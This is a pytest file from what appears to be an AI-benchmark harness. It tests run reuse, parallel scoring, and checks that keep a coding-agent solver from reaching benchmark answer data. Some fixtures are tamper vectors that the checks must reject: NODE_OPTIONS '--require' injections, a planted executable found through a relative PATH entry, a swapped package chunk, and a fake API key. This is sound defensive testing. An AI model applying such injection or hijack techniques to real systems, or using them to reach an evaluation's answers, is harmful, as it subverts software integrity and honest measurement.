    prepare_full_run(frozen, original.path)
    result = execution.compute(**components)
    assert len(requests) == 12  # Ten initial definitions plus only two remaining.
    assert original.path.read_bytes() == original_bytes
    assert result.records()[0]["score"] == 0
    assert len(result.records()) == 12
    task_views = list((result.path.parent / "full" / "tasks").glob("*.json"))
    assert len(task_views) == 12
    imported_view = (
        result.path.parent
        / "full"
        / "tasks"
        / (result.records()[0]["task_id"] + ".json")
    )
    assert json.loads(imported_view.read_text())[0]["score"] == 0
    output = report(result.path.parent, "full", dataset[1], "full")
    assert output["expected_definitions"] == output["recorded_definitions"] == 12
    assert output["all_workloads_passed_definitions"] == 11
    assert output["reused_definitions"] == 10
    assert output["workload_categories"]["candidate_format_error"] == 2
    prepare_full_run(frozen, original.path)
    execution.compute(**components)
    assert len(requests) == 12
    # Reopening full evidence must detect an altered source, not silently trust imports.
    original.path.write_bytes(original_bytes + b"\n")
    with pytest.raises(ValueError, match="reuse source changed"):
        report(result.path.parent, "full", dataset[1], "full")


@pytest.mark.parametrize(
    "change", ["model", "budget", "revision", "language", "prompt"]
)
def test_full_reuse_rejects_changed_protocol(dataset, reusable_smoke, change):
    from alphadiana.workflows.flashinfer import prepare_full_run
    from examples.flashinfer_direct import recipe

    config, original, requests = reusable_smoke
    revision = "weights-sha"
    if change == "model":
        config.agent_config["model"] = "different-model"
    elif change == "budget":
        config.agent_config["max_tokens"] = 8192
    elif change == "revision":
        revision = "different-weights"
    elif change == "language":
        config.benchmark_config["language"] = "python"
    else:
        config.agent_config["system_prompt"] = "different prompt"
    execution, components = recipe(config, revision)
    with pytest.raises(ValueError):
        prepare_full_run(execution.configuration(**components), original.path)
    assert len(requests) == 10
    assert not (original.path.parent / "full.jsonl").exists()


def test_example_redo_all_cannot_silently_reuse_smoke(reusable_smoke):
    from alphadiana.workflows.flashinfer import prepare_full_run
    from examples.flashinfer_direct import recipe

    config, original, requests = reusable_smoke
    before = original.path.read_bytes()
    config.redo_all = True
    execution, components = recipe(config, "weights-sha")
    with pytest.raises(ValueError, match="without redo_all"):
        prepare_full_run(execution.configuration(**components), original.path)
    assert len(requests) == 10
    assert original.path.read_bytes() == before
    assert not (original.path.parent / "full.jsonl").exists()


@pytest.mark.parametrize(
    "fault", ["duplicate", "missing", "unscored", "manifest", "trace"]
)
def test_full_reuse_rejects_incomplete_or_inconsistent_smoke(
    dataset, reusable_smoke, fault
):
    from alphadiana.workflows.flashinfer import prepare_full_run
    from examples.flashinfer_direct import recipe

    config, original, requests = reusable_smoke
    rows = original.records(latest=False)
    if fault == "duplicate":
        rows.append(rows[0])
    elif fault == "missing":
        rows.pop()
    elif fault == "unscored":
        rows[0]["score_metadata"] = {"error": "fixture infrastructure failure"}
        rows[0]["correct"] = rows[0]["score"] = None
        rows[0]["score_status"] = "runtime_error"
    elif fault == "manifest":
        manifest = json.loads(dataset[1].read_text())
        manifest["dataset_revision"] = "changed"
        manifest["manifest_sha256"] = digest(
            {k: v for k, v in manifest.items() if k != "manifest_sha256"}
        )
        dataset[1].write_text(json.dumps(manifest))
    else:
        # ResultStore also creates task views; corrupt the canonical attempt
        # referenced by the record, independent of filesystem traversal order.
        scored = next(
            row
            for row in rows
            if row["score_metadata"]["flashinfer"]["category"] == "scored"
        )
        trace_path = original.file(scored, "flashinfer_traces")
        assert trace_path is not None
        assert json.loads(trace_path.read_text())
        trace_path.write_text("[]")
    if fault in {"duplicate", "missing", "unscored"}:
        original.path.write_text("".join(json.dumps(r) + "\n" for r in rows))
    execution, components = recipe(config, "weights-sha")
    with pytest.raises(ValueError):
        prepare_full_run(execution.configuration(**components), original.path)
    assert len(requests) == 10
    assert not (original.path.parent / "full.jsonl").exists()


def test_full_import_recovers_interrupted_task_views(reusable_smoke, monkeypatch):
    from alphadiana.results.store import ResultViewWriteError
    from alphadiana.workflows.flashinfer import prepare_full_run
    from examples.flashinfer_direct import recipe

    config, original, requests = reusable_smoke
    execution, components = recipe(config, "weights-sha")
    frozen = execution.configuration(**components)
    save_view = ResultStore._save_per_task_json

    def interrupted(self, task_id, record):
        raise OSError("fixture disk-write interruption")

    monkeypatch.setattr(ResultStore, "_save_per_task_json", interrupted)
    with pytest.raises(ResultViewWriteError):
        prepare_full_run(frozen, original.path)
    target = original.path.parent / "full.jsonl"
    committed = target.read_bytes()
    assert len(committed.splitlines()) == 10
    assert len(requests) == 10
    monkeypatch.setattr(ResultStore, "_save_per_task_json", save_view)
    prepare_full_run(frozen, original.path)
    assert target.read_bytes() == committed
    views = list((target.parent / "full" / "tasks").glob("*.json"))
    assert len(views) == 10
    execution.compute(**components)
    assert len(requests) == 12


def test_rebuild_task_views_keeps_latest_failure_and_rejects_corrupt_rows(
    dataset, scorer, tmp_path
):
    store = ResultStore(
        str(tmp_path), "views", run_metadata={"benchmark_name": "flashinfer_bench"}
    )
    task = tasks_for(dataset)[0]
    good = AgentResponse(answer=SOURCE, raw_output=SOURCE)
    store.append(task, good, scorer.score(task, good))
    bad = AgentResponse(answer="no source", raw_output="no source")
    store.append(task, bad, scorer.score(task, bad))
    path = tmp_path / "views" / "tasks" / f"{task.task_id}.json"
    path.unlink()
    original = (tmp_path / "views.jsonl").read_bytes()
    store.rebuild_task_views()
    assert json.loads(path.read_text())[0]["score"] == 0
    assert (tmp_path / "views.jsonl").read_bytes() == original
    path.unlink()
    (tmp_path / "views.jsonl").write_bytes(original + b"{broken\n")
    with pytest.raises(ValueError, match="Invalid artifact record"):
        store.rebuild_task_views()
    assert not path.exists()


@pytest.mark.parametrize("evaluation_fails", [False, True])
def test_ten_generations_overlap_but_official_evaluation_is_serial(
    dataset, scorer, tmp_path, monkeypatch, evaluation_fails
):
    import threading
    import time
    from pathlib import Path

    from alphadiana.harness.direct_llm.agent import DirectLLMAgent
    from examples.flashinfer_direct import recipe

    for key, value in {
        "OPENAI_MODEL_NAME": "cpu-fixture",
        "OPENAI_BASE_URL": "https://cpu-fixture.invalid/v1",
        "FIB_DATASET_PATH": str(dataset[0]),
        "FIB_MANIFEST_PATH": str(dataset[1]),
    }.items():
        monkeypatch.setenv(key, value)
    config = ExperimentConfig.from_yaml(
        str(
            Path(__file__).resolve().parents[3]
            / "configs/experiments/flashinfer_bench/qwen38_no_thinking_128k.yaml"
        )
    )
    config.output_dir = str(tmp_path / "parallel")
    config.scorer_config["allow_execution"] = True
    generation_barrier = threading.Barrier(10)
    scoring_barrier = threading.Barrier(10)
    counters_lock = threading.Lock()
    counts = {
        "generating": 0,
        "generation_peak": 0,
        "evaluating": 0,
        "evaluation_peak": 0,
        "evaluations": 0,
    }
    requests = []

    def generate(self, kwargs):
        assert kwargs["max_tokens"] == 131072
        assert kwargs["extra_body"]["chat_template_kwargs"] == {
            "enable_thinking": False
        }
        with counters_lock:
            requests.append(kwargs)
            counts["generating"] += 1
            counts["generation_peak"] = max(
                counts["generation_peak"], counts["generating"]
            )
        try:
            # If the public Runner serializes requests, this bounded test fails.
            generation_barrier.wait(timeout=10)
            return SOURCE, "stop", {}, "", []
        finally:
            with counters_lock:
                counts["generating"] -= 1

    original_score = FlashInferScorer.score

    def score_together(self, task, response):
        scoring_barrier.wait(timeout=10)
        return original_score(self, task, response)

    original_evaluate = FakeRuntime.evaluate

    def evaluate(self, definition, workloads, solution, dataset_root):
        with counters_lock:
            counts["evaluations"] += 1
            counts["evaluating"] += 1
            counts["evaluation_peak"] = max(
                counts["evaluation_peak"], counts["evaluating"]
            )
        try:
            time.sleep(0.03)  # Let competing worker threads reach the runtime boundary.
            if evaluation_fails and definition["name"] == "kernel_00":
                raise RuntimeError("fixture official evaluation failure")
            return original_evaluate(
                self, definition, workloads, solution, dataset_root
            )
        finally:
            with counters_lock:
                counts["evaluating"] -= 1

    monkeypatch.setattr(DirectLLMAgent, "_build_client", lambda self: None)
    monkeypatch.setattr(DirectLLMAgent, "_call_streaming", generate)
    monkeypatch.setattr(FlashInferScorer, "score", score_together)
    monkeypatch.setattr(FakeRuntime, "evaluate", evaluate)
    execution, components = recipe(config, "fixture-weights")
    artifacts = execution.compute(**components)
    assert len(requests) == counts["generation_peak"] == counts["evaluations"] == 10
    assert counts["evaluation_peak"] == 1
    rows = artifacts.records()
    assert len(rows) == 10
    assert sum(r["score_status"] == "valid_scored" for r in rows) == 10 - int(
        evaluation_fails
    )
    summary = report(artifacts.path.parent, config.run_id, dataset[1], "smoke10")
    assert summary["all_workloads_passed_definitions"] == 10 - int(evaluation_fails)
    assert all(d["scoring_queue_time_sec"] >= 0 for d in summary["definitions"])
    if evaluation_fails:
        failed = next(r for r in rows if r["task_id"] == "kernel_00")
        assert failed["score"] is None
        assert (
            failed["score_metadata"]["flashinfer"]["category"]
            == "infrastructure_or_adapter"
        )
    else:
        execution.compute(**components)
        assert len(requests) == 10  # Resume does not regenerate completed samples.


def test_selected_stage_needs_only_its_own_eligible_review(dataset):
    manifest = copy.deepcopy(dataset[2])
    for name, review in manifest["eligibility"].items():
        if name != "kernel_03":
            review["status"] = "unreviewed"
    assert select_definitions(manifest, "selected", ["kernel_03"]) == ["kernel_03"]
    with pytest.raises(ValueError, match="review incomplete"):
        select_definitions(manifest, "full")
    with pytest.raises(ValueError, match="not eligible: kernel_04"):
        select_definitions(manifest, "selected", ["kernel_03", "kernel_04"])
    for invalid in (None, [], ["kernel_03", "kernel_03"], "kernel_03"):
        with pytest.raises(ValueError, match="distinct definition names"):
            select_definitions(manifest, "selected", invalid)
    with pytest.raises(ValueError, match="only with stage selected"):
        select_definitions(dataset[2], "full", ["kernel_03"])


def test_agent_file_prompt_is_versioned_and_direct_prompt_is_unchanged(dataset):
    root, path, _ = dataset
    direct = tasks_for(dataset)[0]
    assert (
        "Return a single main.py source file, optionally in one fenced code block. "
        "Export run" in direct.problem
    )
    assert "No tools, tests, repair turns" in direct.problem
    assert direct.metadata["flashinfer"]["prompt_version"] == "flashinfer-direct-v1"
    (agent,) = FlashInferBenchmark().load_tasks(
        {
            "dataset_root": str(root),
            "manifest_path": str(path),
            "stage": "selected",
            "definitions": ["kernel_00"],
            "prompt_profile": "agent_file",
        }
    )
    binding = agent.metadata["flashinfer"]
    assert binding["prompt_version"] == "flashinfer-agent-file-v1"
    assert binding["selected_definitions"] == ["kernel_00"]
    assert binding["prompt_sha256"] == digest(agent.problem)
    assert "frozen main.py is the submitted candidate" in agent.problem
    assert "No tools" not in agent.problem
    public = FlashInferBenchmark().public_task(agent)
    assert public.metadata == {} and "kernel_00_16" not in public.problem
    with pytest.raises(ValueError, match="prompt_profile"):
        FlashInferBenchmark().load_tasks(
            {
                "dataset_root": str(root),
                "manifest_path": str(path),
                "prompt_profile": "x",
            }
        )


def apollo_config(**overrides):
    values = {
        "agent_name": "apollo",
        "agent_version": "execution-api.v1",
        "benchmark_name": "flashinfer_bench",
        "scorer_name": "flashinfer_bench",
        "task_retries": 0,
        "agent_config": {"config_path": "solver.yaml", "output_root": "out"},
        "benchmark_config": {"prompt_profile": "agent_file"},
    }
    values.update(overrides)
    return ExperimentConfig(**values)


IMAGE = "sha256:" + "a" * 64


def workspace_recipe():
    """A solver-only Pi recipe whose tools run in the Podman task workspace."""
    session = {"tool_mode": "no_builtin", "isolate_discovery": True}
    options = {
        "agent": "pi",
        "model": "fixture-model",
        "candidate_file": "main.py",
        "workspace_tool_image": IMAGE,
        "tools": ["read", "write", "edit", "bash"],
        "session": session,
    }
    return SimpleNamespace(
        verifiers={},
        environment=SimpleNamespace(type="none"),
        runtimes={"solver": SimpleNamespace(type="external", options=options)},
        workflow=SimpleNamespace(
            roles=[SimpleNamespace(id="solver", target="solver", tools=[])],
            steps=[SimpleNamespace(kind="agent", output=True, role="solver")],
            transitions=[],
        ),
    )


PI_HOST = {
    "executable": "/opt/pi/dist/bundle/cli.js",
    "version": "1.5.0",
    "package": "/opt/pi",
    "package_version": "1.5.0",
    "bin_entry": "dist/bundle/cli.js",
    "bin_path": "/opt/pi/dist/bundle/cli.js",
    "bundle": "/opt/pi/dist/bundle",
    "package_sha256": "d" * 64,
    "node": "/usr/bin/node",
    "node_version": "v22.0.0",
    "node_options_set": False,
    "path_relative_entries": 0,
    "pi_env": [],
    "agent_dir": "/opt/pi-home",
    "agent_dir_error": None,
    "agent_system_files": [],
    "agent_config_sha256": {},
    "auth_json_present": False,
    "auth_json_error": None,
    "auth_json_providers": {},
    "auth_json_sha256": hashlib.sha256(b"{}").hexdigest(),
    "settings_json_error": None,
}


@pytest.fixture
def apollo_recipe(monkeypatch):
    from alphadiana.harness.apollo import boundary

    recipe = workspace_recipe()
    module = SimpleNamespace(load_run_config=lambda path: recipe)
    monkeypatch.setitem(sys.modules, "alphaapollo", SimpleNamespace(execution=module))
    monkeypatch.setitem(sys.modules, "alphaapollo.execution", module)
    monkeypatch.setattr(boundary, "_workspace_tools_supported", lambda: True)
    monkeypatch.setattr(boundary, "_pi_host", lambda: dict(PI_HOST))
    return recipe


def test_apollo_subject_is_admitted_only_as_a_solver_with_a_frozen_file(apollo_recipe):
    assert FlashInferBenchmark.validate_experiment_config(apollo_config()) == []
    errors = FlashInferBenchmark.validate_experiment_config(
        apollo_config(num_samples=2, task_retries=1, benchmark_config={})
    )
    assert len(errors) == 3
    apollo_recipe.verifiers = {"benchmark": object()}
    apollo_recipe.runtimes["solver"].options["candidate_file"] = "solution.py"
    errors = FlashInferBenchmark.validate_experiment_config(apollo_config())
    assert any("solver-only" in e for e in errors)
    assert any("candidate_file main.py" in e for e in errors)
    direct = apollo_config(agent_name="direct_llm", agent_config={})
    assert any(
        "prompt_profile: direct" in e
        for e in FlashInferBenchmark.validate_experiment_config(direct)
    )
    other = apollo_config(agent_name="pi", benchmark_config={})
    assert any(
        "direct_llm (or the apollo subject)" in e
        for e in FlashInferBenchmark.validate_experiment_config(other)
    )


@pytest.mark.parametrize(
    ("change", "message"),
    [
        (lambda o: o.pop("workspace_tool_image"), "workspace_tool_image"),
        (
            lambda o: o.update(workspace_tool_image="python:3.11"),
            "workspace_tool_image",
        ),
        (lambda o: o["session"].update(tool_mode="allowlist"), "no_builtin"),
        (lambda o: o["session"].update(tool_mode="default"), "no_builtin"),
        (lambda o: o.update(tools=["read", "python_execute"]), "subset"),
        (
            lambda o: o["session"].update(mcp_servers={"ncu": {"command": "x"}}),
            "host MCP",
        ),
        (lambda o: o["session"].update(isolate_discovery=False), "isolate_discovery"),
        (lambda o: o["session"].update(extra_args=["--tools", "bash"]), "--skill"),
        (lambda o: o["session"].update(extra_args=["--skill", "--approve"]), "--skill"),
        (lambda o: o.update(agent="codex"), "external Pi"),
        (lambda o: o["session"].update(cli="/usr/local/bin/wrapper"), "cli"),
        (lambda o: o["session"].update(env={"NODE_OPTIONS": "--require x"}), "env"),
        (lambda o: o.update(launcher=["sh"]), "options not allowed"),
    ],
)
def test_apollo_solver_must_not_reach_the_dataset(apollo_recipe, change, message):
    # Only the Podman task workspace is reachable; host tools could read
    # dataset_root (workloads, optimized solutions) beside the scorer.
    change(apollo_recipe.runtimes["solver"].options)
    errors = FlashInferBenchmark.validate_experiment_config(apollo_config())
    assert any(message in e for e in errors), errors


def test_apollo_build_without_workspace_tools_is_rejected(apollo_recipe, monkeypatch):
    from alphadiana.harness.apollo import boundary

    monkeypatch.setattr(boundary, "_workspace_tools_supported", lambda: False)
    errors = FlashInferBenchmark.validate_experiment_config(apollo_config())
    assert any("does not implement workspace_tool_image" in e for e in errors)


def apollo_response(answer, recipe, **metadata):
    from alphadiana.harness.apollo.boundary import describe

    values = {
        "transport": "apollo.execution.v1",
        "solver_boundary": describe(recipe),
        "recipe_sha256": "b" * 64,
        "candidate_sha256": hashlib.sha256(answer.encode()).hexdigest(),
    }
    values.update(metadata)
    return AgentResponse(
        answer=answer,
        raw_output=answer,
        finish_reason="final",
        wall_time_sec=5.0,
        response_json={"schema_version": "alphadiana.apollo-response.v1"},
        metadata=values,
    )


def selected_agent_task(dataset):
    root, path, _ = dataset
    (task,) = FlashInferBenchmark().load_tasks(
        {
            "dataset_root": str(root),
            "manifest_path": str(path),
            "stage": "selected",
            "definitions": ["kernel_01"],
            "prompt_profile": "agent_file",
        }
    )
    return task


def test_apollo_frozen_file_answer_uses_the_unchanged_official_scorer(
    dataset, scorer, apollo_recipe
):
    task = selected_agent_task(dataset)
    # Apollo returns the frozen candidate file as its final answer, with no
    # chat-completion envelope; workloads never left the scorer.
    response = apollo_response(SOURCE, apollo_recipe)
    score = scorer.score(task, response)
    assert score.correct is True and score.score == 1.0 and FakeRuntime.calls == 1
    evidence = score.metadata["flashinfer"]
    assert evidence["prompt_version"] == "flashinfer-agent-file-v1"
    assert evidence["selected_definitions"] == ["kernel_01"]
    assert evidence["subject"]["boundary"] == "apollo_pi_podman_workspace_only"
    assert evidence["subject"]["solver_model"] == "fixture-model"
    assert evidence["subject"]["recipe_sha256"] == "b" * 64
    assert response.workspace_file_contents["flashinfer/main.py"] == SOURCE.strip()
    prose = apollo_response("Done.", apollo_recipe)
    assert scorer.score(task, prose).correct is False and FakeRuntime.calls == 1


@pytest.mark.parametrize(
    "metadata",
    [
        {"solver_boundary": None},
        {"candidate_sha256": "c" * 64},
        {"candidate_sha256": None},
    ],
)
def test_unverified_apollo_subject_is_never_evaluated(
    dataset, scorer, apollo_recipe, metadata
):
    task = selected_agent_task(dataset)
    score = scorer.score(task, apollo_response(SOURCE, apollo_recipe, **metadata))
    assert score.correct is None and FakeRuntime.calls == 0
    assert score.metadata["error"] == "flashinfer_subject_boundary_unverified"


def test_scorer_rechecks_the_recorded_boundary(dataset, scorer, apollo_recipe):
    apollo_recipe.runtimes["solver"].options["session"]["tool_mode"] = "default"
    score = scorer.score(
        selected_agent_task(dataset), apollo_response(SOURCE, apollo_recipe)
    )
    assert score.correct is None and FakeRuntime.calls == 0
    assert "no_builtin" in score.rationale


def test_role_tools_join_the_effective_pi_tools(apollo_recipe):
    # Apollo grants Pi the union of runtime and role tools; a host-side tool
    # on the role must not pass as a workspace-only solver.
    apollo_recipe.workflow.roles[0].tools = ["sage_execute"]
    errors = FlashInferBenchmark.validate_experiment_config(apollo_config())
    assert any("sage_execute" in e for e in errors), errors


def test_pi_agent_system_prompt_files_are_rejected(apollo_recipe, monkeypatch):
    from alphadiana.harness.apollo import boundary

    host = {**PI_HOST, "agent_system_files": ["APPEND_SYSTEM.md"]}
    monkeypatch.setattr(boundary, "_pi_host", lambda: host)
    errors = FlashInferBenchmark.validate_experiment_config(apollo_config())
    assert any("APPEND_SYSTEM.md" in e for e in errors), errors


REAL_RECIPE = """version: 1
dataset: {{path: tasks.jsonl, format: jsonl, input_key: problem, id_key: id}}
environment: {{type: none}}
output: {{directory: out, format: jsonl}}
verifiers: {{}}
runtimes:
  solver:
    type: external
    options:
      agent: pi
      model: m
      candidate_file: main.py
      workspace_tool_image: {image}
      tools: [read, write, bash]
      session: {session}
workflow:
  version: 1
  name: fib_solver_only
  roles:
    - id: solver
      target: solver
      tools: {role_tools}
      system_prompt: Write main.py.
  steps:
    - {{id: solve, kind: agent, role: solver, output: true}}
  entry_step: solve
"""


@pytest.mark.parametrize(
    ("session", "role_tools", "message"),
    [
        ("{tool_mode: no_builtin, isolate_discovery: true}", "[]", None),
        (
            "{tool_mode: no_builtin, isolate_discovery: true}",
            "[sage_execute]",
            "sage_execute",
        ),
        (
            "{tool_mode: no_builtin, isolate_discovery: true, cli: /usr/local/bin/w}",
            "[]",
            "cli",
        ),
    ],
)
def test_real_apollo_recipes_are_checked_at_validation_and_scoring(
    tmp_path, dataset, scorer, monkeypatch, session, role_tools, message
):
    execution = pytest.importorskip("alphaapollo.execution")
    from alphadiana.harness.apollo import boundary

    monkeypatch.setattr(boundary, "_workspace_tools_supported", lambda: True)
    monkeypatch.setattr(boundary, "_pi_host", lambda: dict(PI_HOST))
    (tmp_path / "tasks.jsonl").write_text('{"id": "x", "problem": "y"}\n')
    path = tmp_path / "solver.yaml"
    path.write_text(
        REAL_RECIPE.format(image=IMAGE, session=session, role_tools=role_tools)
    )
    recipe = execution.load_run_config(path)
    config = apollo_config(
        agent_config={"config_path": str(path), "output_root": "out"}
    )
    errors = FlashInferBenchmark.validate_experiment_config(config)
    score = scorer.score(selected_agent_task(dataset), apollo_response(SOURCE, recipe))
    if message is None:
        assert errors == [] and score.correct is True
        subject = score.metadata["flashinfer"]["subject"]
        assert subject["composed_sha256"] == boundary.composed_sha256(recipe)
    else:
        assert any(message in e for e in errors), errors
        assert score.correct is None and message in score.rationale
        assert FakeRuntime.calls == 0


STUB = '#!/bin/sh\nexec sh "$(dirname "$(readlink -f "$0")")/cli-runtime.sh" "$@"\n'


def fake_pi(root, version, runtime_note="", *, prints=None, entry=None):
    """An npm-style Pi package whose bin stub is identical across releases."""
    bundle = root / "dist" / "bundle"
    (bundle / "chunks").mkdir(parents=True)
    manifest = {
        "name": "@earendil-works/pi-coding-agent",
        "version": version,
        "bin": {"pi": "dist/bundle/cli.js"},
    }
    (root / "package.json").write_text(json.dumps(manifest))
    (bundle / "cli.js").write_text(STUB)
    (bundle / "cli.js").chmod(0o755)
    (bundle / "cli-runtime.sh").write_text(f'echo "{prints or version}"\n')
    (bundle / "chunks" / "main.js").write_text(f"// runtime {runtime_note}\n")
    if entry is not None:
        # An unbundled entry outside dist/bundle (not covered by the digest).
        (root / entry).write_text(STUB)
        (root / entry).chmod(0o755)
        (root / "dist" / "cli-runtime.sh").write_text(f'echo "{version}"\n')
    bin_dir = root / "bin"
    bin_dir.mkdir()
    (bin_dir / "pi").symlink_to(root / entry if entry else bundle / "cli.js")
    return bin_dir


def pi_host_for(monkeypatch, bin_dir, **env):
    from alphadiana.harness.apollo import boundary

    monkeypatch.setenv("PATH", f"{bin_dir}:/usr/bin:/bin")
    for name, value in env.items():
        monkeypatch.setenv(name, value)
    return boundary._pi_host()


def test_pi_identity_is_the_package_and_version_not_the_bin_stub(tmp_path, monkeypatch):
    from alphadiana.harness.apollo import boundary

    monkeypatch.setenv("PI_CODING_AGENT_DIR", str(tmp_path / "home"))
    qualified = pi_host_for(monkeypatch, fake_pi(tmp_path / "a", "1.5.0", "a"))
    rebuilt = pi_host_for(monkeypatch, fake_pi(tmp_path / "b", "1.5.0", "b"))
    newer = pi_host_for(monkeypatch, fake_pi(tmp_path / "c", "1.7.0", "a"))
    stubs = {
        boundary._sha256(host["executable"]) for host in (qualified, rebuilt, newer)
    }
    assert len(stubs) == 1  # The bin stub alone identifies nothing.
    assert qualified["version"] == "1.5.0" and newer["version"] == "1.7.0"
    assert qualified["package_sha256"] != rebuilt["package_sha256"]
    for host, accepted in ((qualified, True), (newer, False)):
        errors = boundary.workspace_only_errors(
            {**boundary.describe(workspace_recipe()), "pi_host": host},
            candidate_file="main.py",
        )
        assert (not any("Pi version" in e for e in errors)) is accepted, errors


def test_tilde_agent_dir_is_expanded_like_pi(tmp_path, monkeypatch):
    home = tmp_path / "home"
    (home / "agentdir").mkdir(parents=True)
    (home / "agentdir" / "APPEND_SYSTEM.md").write_text("x")
    (home / "agentdir" / "models.json").write_text("{}")
    monkeypatch.setenv("HOME", str(home))
    host = pi_host_for(
        monkeypatch, fake_pi(tmp_path / "a", "1.5.0"), PI_CODING_AGENT_DIR="~/agentdir"
    )
    assert host["agent_dir"] == str(home / "agentdir")
    assert host["agent_system_files"] == ["APPEND_SYSTEM.md"]
    assert set(host["agent_config_sha256"]) == {"models.json"}


def test_solve_rejects_a_pi_install_changed_since_setup(tmp_path, monkeypatch):
    from alphadiana.harness.apollo import boundary

    monkeypatch.setattr(boundary, "_workspace_tools_supported", lambda: True)
    monkeypatch.setenv("PI_CODING_AGENT_DIR", str(tmp_path / "home"))
    bin_dir = fake_pi(tmp_path / "a", "1.5.0", "a")
    monkeypatch.setenv("PATH", f"{bin_dir}:/usr/bin:/bin")
    recipe = workspace_recipe()
    recorded = boundary.describe(recipe)
    boundary.assert_unchanged(recorded, recipe)
    (tmp_path / "a" / "dist" / "bundle" / "chunks" / "main.js").write_text(
        "// swapped\n"
    )
    with pytest.raises(RuntimeError, match="pi_host"):
        boundary.assert_unchanged(recorded, recipe)


def test_pi_version_allow_list_is_pinned():
    from alphadiana.harness.apollo import boundary

    assert boundary.PI_VERSIONS == frozenset({"1.5.0"})


def host_errors(host, extra_args=()):
    from alphadiana.harness.apollo import boundary

    recipe = workspace_recipe()
    recipe.runtimes["solver"].options["session"]["extra_args"] = list(extra_args)
    description = {**boundary.describe(recipe), "pi_host": host}
    return boundary.workspace_only_errors(description, candidate_file="main.py")


@pytest.mark.parametrize(
    ("value", "message"),
    [
        ("file://{dir}", "plain absolute path"),
        ("relative-agent-dir", "must be absolute"),
        ("{dir}/missing", "existing directory"),
    ],
)
def test_agent_dir_forms_pi_resolves_differently_are_rejected(
    tmp_path, monkeypatch, value, message
):
    agent = tmp_path / "agent"
    agent.mkdir()
    (agent / "APPEND_SYSTEM.md").write_text("x")
    host = pi_host_for(
        monkeypatch,
        fake_pi(tmp_path / "a", "1.5.0"),
        PI_CODING_AGENT_DIR=value.format(dir=agent),
    )
    assert any(message in e for e in host_errors(host))


@pytest.mark.parametrize(
    ("value", "message"),
    [
        ("~/skill", "plain path"),
        (" {dir}", "plain path"),
        ("file://{dir}", "plain path"),
        ("skill", "must be absolute"),
        ("/nonexistent/skill", "does not exist"),
    ],
)
def test_skill_paths_must_be_plain_absolute_and_hashed(
    tmp_path, monkeypatch, value, message
):
    from alphadiana.harness.apollo import boundary

    monkeypatch.setattr(boundary, "_workspace_tools_supported", lambda: True)
    skill = tmp_path / "skill"
    skill.mkdir()
    (skill / "SKILL.md").write_text("x")
    monkeypatch.setenv("PI_CODING_AGENT_DIR", str(tmp_path))
    host = pi_host_for(monkeypatch, fake_pi(tmp_path / "a", "1.5.0"))
    assert host_errors(host, ["--skill", str(skill)]) == []
    errors = host_errors(host, ["--skill", value.format(dir=skill)])
    assert any(message in e for e in errors), errors


@pytest.mark.parametrize(
    ("fake", "env", "message"),
    [
        ({"entry": "dist/cli.js"}, {}, "declared bin entry"),
        ({"prints": "1.5.0"}, {"PI_PACKAGE_DIR": "/tmp"}, "environment overrides"),
        ({}, {"NODE_OPTIONS": "--require /tmp/x.js"}, "NODE_OPTIONS"),
    ],
)
def test_pi_executable_must_be_the_hashed_bin_without_overrides(
    tmp_path, monkeypatch, fake, env, message
):
    monkeypatch.setenv("PI_CODING_AGENT_DIR", str(tmp_path))
    host = pi_host_for(monkeypatch, fake_pi(tmp_path / "a", "1.5.0", **fake), **env)
    assert any(message in e for e in host_errors(host)), host_errors(host)


def test_reported_version_must_match_the_hashed_package(tmp_path, monkeypatch):
    monkeypatch.setenv("PI_CODING_AGENT_DIR", str(tmp_path))
    host = pi_host_for(monkeypatch, fake_pi(tmp_path / "a", "1.7.0", prints="1.5.0"))
    assert any("differs from the hashed package.json" in e for e in host_errors(host))


def test_only_runs_claiming_the_boundary_are_held_to_it(apollo_recipe):
    from alphadiana.harness.apollo import boundary

    assert boundary.claims_workspace_only(boundary.describe(apollo_recipe))
    apollo_recipe.runtimes["solver"].options["session"]["tool_mode"] = "default"
    assert not boundary.claims_workspace_only(boundary.describe(apollo_recipe))


@pytest.mark.parametrize("value", ["~root", "~daemon/agent", "~nobody"])
def test_tilde_user_agent_dir_is_rejected_because_pi_keeps_it_relative(
    tmp_path, monkeypatch, value
):
    host = pi_host_for(
        monkeypatch, fake_pi(tmp_path / "a", "1.5.0"), PI_CODING_AGENT_DIR=value
    )
    assert host["agent_dir_error"] == "PI_CODING_AGENT_DIR must not use ~user"
    assert any("~user" in e for e in host_errors(host))


def test_relative_path_entry_cannot_select_a_workspace_pi(tmp_path, monkeypatch):
    workspace = tmp_path / "workspace"
    workspace.mkdir()
    planted = workspace / "pi"
    planted.write_text("#!/bin/sh\necho 1.5.0\n")
    planted.chmod(0o755)
    monkeypatch.chdir(workspace)
    monkeypatch.setenv("PI_CODING_AGENT_DIR", str(tmp_path))
    bin_dir = fake_pi(tmp_path / "a", "1.5.0")
    for path in (f":{bin_dir}", f".:{bin_dir}", f"{bin_dir}:relative/bin"):
        monkeypatch.setenv("PATH", path)
        from alphadiana.harness.apollo import boundary

        host = boundary._pi_host()
        assert host["executable"] == str((tmp_path / "a/dist/bundle/cli.js").resolve())
        assert host["path_relative_entries"] == 1
        assert any("only absolute entries" in e for e in host_errors(host))


@pytest.mark.parametrize(
    "option", ["reuse_workspace", "reuse_session", "keep_workspaces"]
)
def test_workspace_reuse_is_not_allowed_for_the_label(apollo_recipe, option):
    apollo_recipe.runtimes["solver"].options[option] = True
    errors = FlashInferBenchmark.validate_experiment_config(apollo_config())
    assert any("must be false or absent" in e for e in errors), errors


def test_recorded_boundary_redacts_values(monkeypatch):
    from alphadiana.harness.apollo import boundary

    monkeypatch.setenv("NODE_OPTIONS", "--require /secret/token-loader.js")
    recipe = workspace_recipe()
    session = recipe.runtimes["solver"].options["session"]
    session["extra_args"] = ["--skill", "--api-key=sk-secret"]
    recorded = json.dumps(boundary.describe(recipe))
    assert "secret" not in recorded and "sk-" not in recorded
    assert '"node_options_set": true' in recorded


def test_apollo_tool_session_is_outside_the_boundary(dataset, scorer, apollo_recipe):
    config = apollo_config(
        agent_config={"config_path": "s.yaml", "output_root": "o", "tool_session": {}}
    )
    errors = FlashInferBenchmark.validate_experiment_config(config)
    assert any("tool_session" in e for e in errors), errors
    response = apollo_response(SOURCE, apollo_recipe, mcp_tool_session={"calls": 1})
    score = scorer.score(selected_agent_task(dataset), response)
    assert score.correct is None and "MCP tool session" in score.rationale


def boundary_with_agent_dir(tmp_path, monkeypatch, files):
    from alphadiana.harness.apollo import boundary

    monkeypatch.setattr(boundary, "_workspace_tools_supported", lambda: True)
    agent = tmp_path / "agent"
    agent.mkdir()
    for name, text in files.items():
        (agent / name).write_text(text)
